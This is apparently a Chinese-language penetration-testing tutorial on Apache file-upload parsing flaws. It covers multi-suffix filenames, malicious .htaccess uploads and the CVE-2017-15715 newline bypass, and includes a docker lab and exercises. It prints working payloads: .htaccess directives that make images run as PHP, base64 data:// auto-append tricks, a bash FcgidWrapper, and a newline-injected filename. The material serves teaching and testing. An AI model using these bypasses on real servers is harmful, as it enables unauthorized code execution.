Apache
========================================

本节导学
----------------------------------------
- 学完能做到：判断一个 Apache 站点是否会被"上传图片却当脚本执行"，并写出可落地的后缀、``.htaccess``、换行符三条利用路径。
- 前置知识：文件上传点的判断（见 ``vuln/language/php``）、HTTP 请求构造（见 ``basic/web``）。
- 在真实工作中的位置：上传点几乎每个系统都有，能不能执行取决于中间件怎么解析后缀。这一页是把"传上去了"变成"执行了"的关键一环。

原理
----------------------------------------
Apache 判断一个文件用什么处理器，靠"从右往左找第一个它能识别的后缀"。
它不认识的后缀会被跳过，直到找到 ``.php`` 这类已注册的处理器为止。

类比：海关查行李按标签分类。标签写着"衣物"就放进衣物通道；标签写着不认识的字，关员不会拒收，而是继续往左看下一个标签。你把"刀"的标签写在中间，最后贴一个"衣物"，照样进衣物通道。

因果链：

1. 上传点校验的是后缀白名单（只允许 ``.jpg``）或 ``Content-Type``。
2. Apache 的解析规则与校验规则不一致：它按"最右可识别后缀"决定处理器。
3. 于是 ``test.php.jpg``、``test.php.x1.x2`` 这类文件名通过校验，却被 PHP 执行。
4. 若还能上传 ``.htaccess``，连文件名都不用凑，直接把 ``.jpg`` 注册成 PHP。

一句话判据：校验看最后一个后缀，Apache 看最右可识别后缀；两者不一致就有空间。

分类与判断
----------------------------------------
按利用路径分四类，判据是"你能控制文件名，还是能控制目录里的配置文件"：

- 多后缀：``test.php.x1.x2.x3``，其中 x1、x2、x3 未在 ``mime.types`` 中定义。判据是服务端只校验最后一个后缀。
- ``.htaccess``：``AllowOverride`` 开启时可上传该文件改写解析规则。判据是上传目录允许点开头的文件。
- 换行符绕过：``CVE-2017-15715``，文件名 ``xx.php%0A`` 绕过黑名单。判据是 Apache 2.4.0 至 2.4.29 且用 ``FilesMatch`` 做黑名单。
- 配置型暴露：``Options +Indexes`` 导致目录遍历，``Options +ExecCGI`` 允许 CGI 执行。

前置知识速查
----------------------------------------
多后缀的判定，先在本机确认 Apache 的行为：

::

    # 上传后访问，若返回 PHP 解析结果即成立
    curl -s http://TARGET/uploads/test.php.jpg
    应看到：脚本输出（如 phpinfo 的 HTML），而不是图片二进制

``.htaccess`` 的四类写法，按目标不同选一种：

::

    # 让 .jpg 被当作 PHP 解析
    AddType application/x-httpd-php .jpg

    # 把自身当作 PHP 代码追加执行（内容写在注释里）
    php_value auto_append_file .htaccess
    #<?php phpinfo();

    # 以 CGI 方式执行
    Options ExecCGI
    AddHandler cgi-script .jpg

    # FastCGI 场景下指定解释器
    Options +ExecCGI
    AddHandler fcgid-script .gif
    FcgidWrapper "/bin/bash" .gif

远程包含与 data 协议，用于不落盘执行：

::

    php_flag allow_url_include 1
    php_value auto_append_file data://text/plain;base64,PD9waHAgcGhwaW5mbygpOw==
    php_value auto_append_file data://text/plain,%3C%3Fphp+phpinfo%28%29%3B

环境准备
----------------------------------------
起一个带上传功能的 Apache + PHP 环境：

::

    docker run -d --name apache-lab -p PORT:80 php:8-apache
    # 需要 mod_php 行为时用 php:7.4-apache，AllowOverride 需在配置里设为 All

准备一个上传点（自写一个 ``<form enctype="multipart/form-data">`` 即可），并在容器内确认 ``AllowOverride`` 的值。

分步实操
----------------------------------------
Step 1：确认解析行为
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：先传一个最朴素的组合，确认服务端到底按哪个后缀解析。

::

    test.php.jpg    → 访问后返回图片二进制 = 不解析
    test.jpg.php    → 访问后返回脚本输出 = 按最后后缀解析

怎么判读：前者不解析说明站点不在"多后缀"漏洞范围内，后者能执行只说明后缀白名单没做，属于普通上传漏洞。真正的多后缀场景是 ``test.php.x1`` 被解析。

Step 2：多后缀绕过白名单
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：白名单只允许图片后缀时，加一个 Apache 不认识的中间后缀。

::

    文件名：test.php.x1
    文件名：test.php.x1.x2.x3
    应看到：x1/x2/x3 不在 mime.types 里时被跳过，最终按 php 解析

怎么判读：访问返回脚本输出即成立。若服务端同时校验"文件名中不得出现 php"，这条路会被拦，转 Step 3。

Step 3：上传 .htaccess 改写规则
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：能往目标目录写 ``.htaccess`` 时，不必凑文件名，直接改解析规则。

::

    # 文件 1：.htaccess
    AddType application/x-httpd-php .jpg

    # 文件 2：shell.jpg，内容是 PHP 代码
    <?php echo "ok"; ?>
    访问 http://TARGET/uploads/shell.jpg
    应看到：ok

怎么判读：访问返回 ``ok`` 说明规则生效。返回源码说明 ``AllowOverride None``，这条路不通。上传 ``.htaccess`` 常被前端拦，用抓包改文件名即可。

Step 4：换行符绕过黑名单
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：黑名单用正则匹配 ``.php$`` 时，在文件名末尾插入换行。

::

    # 原始请求体里文件名写成（%0A 为换行）
    Content-Disposition: form-data; name="file"; filename="xx.php\x0A"
    应看到：文件以 xx.php 落盘，访问即执行

怎么判读：这条只影响特定版本（Apache 2.4.0 至 2.4.29），且要求黑名单用 ``FilesMatch`` 匹配 ``$``。落盘后用 ``ls`` 看真实文件名是否存在换行。

Step 5：目录遍历与 CGI
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：确认配置层面的暴露面，往往比后缀绕过更省事。

::

    curl -s http://TARGET/uploads/ | head
    应看到：目录列表（说明 Options +Indexes 开启）

    curl -s http://TARGET/cgi-bin/test.cgi
    应看到：CGI 被执行（说明 Options ExecCGI 与 cgi 处理器开启）

Step 6：lighttpd 的同类问题
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：换一种中间件，验证"路径后接脚本名"的通用形态。

::

    http://TARGET/xx.jpg/xx.php
    应看到：xx.jpg 被当作 xx.php 执行

怎么判读：这是解析器把"路径中的脚本名"当作执行目标的通用缺陷，Apache + FastCGI、IIS 7 与老版本 Nginx 都有同类形态。

验证与判读
----------------------------------------
成功判据：上传的文件被服务端当作脚本执行（返回脚本输出而不是源码或二进制）；执行结果可复现（换文件名、换目录仍成立）；能说明触发条件（多后缀、``.htaccess``、版本）。

失败时先查三件事：文件名是否被重命名（很多框架会强制改后缀）；上传目录是否禁止执行（``php_admin_flag engine off``）；``AllowOverride`` 是否允许 ``.htaccess`` 生效。

常见坑
----------------------------------------
- 只在本地测 ``test.php.jpg`` 就下结论。多数环境按最后后缀解析，这么测必然失败。
- 忽略文件名重命名。框架把文件存成随机名时，后缀绕过整条路都不成立。
- 忘看 ``AllowOverride``。``.htaccess`` 上传成功后不生效，多半是它被设为 ``None``。
- 把 ``%0A`` 用在错误版本上。只有特定版本与配置组合才成立，报告要写清版本。
- 上传目录被单独禁用执行。看 ``<Directory>`` 里的 ``php_admin_flag``，而不是只看主配置。

练习
----------------------------------------
1. 在本地 Apache 上验证 ``test.php.x1`` 是否被解析，并给出 ``mime.types`` 里与它相关的规则。
2. 上传一个 ``.htaccess`` 把 ``.png`` 注册成 PHP，验证生效与失效的两种配置差异。
3. 判断一个站点的上传目录是否禁止执行，给出验证命令。
4. 综合题：目标只允许 ``.jpg``、会把文件重命名为 UUID、且 ``AllowOverride None``。判断还有哪条路可走，若没有说明原因。

小结
----------------------------------------
Apache 按最右可识别后缀选处理器；校验规则与解析规则不一致即产生空间；三条主路是多后缀、``.htaccess``、换行符。

参考链接
----------------------------------------
- `Apache 上传绕过（CVE-2017-15715） <https://www.leavesongs.com/PENETRATION/apache-cve-2017-15715-vulnerability.html>`_
- `Apache HTTP Server 文档：htaccess <https://httpd.apache.org/docs/2.4/howto/htaccess.html>`_
- `PortSwigger: File upload <https://portswigger.net/web-security/file-upload>`_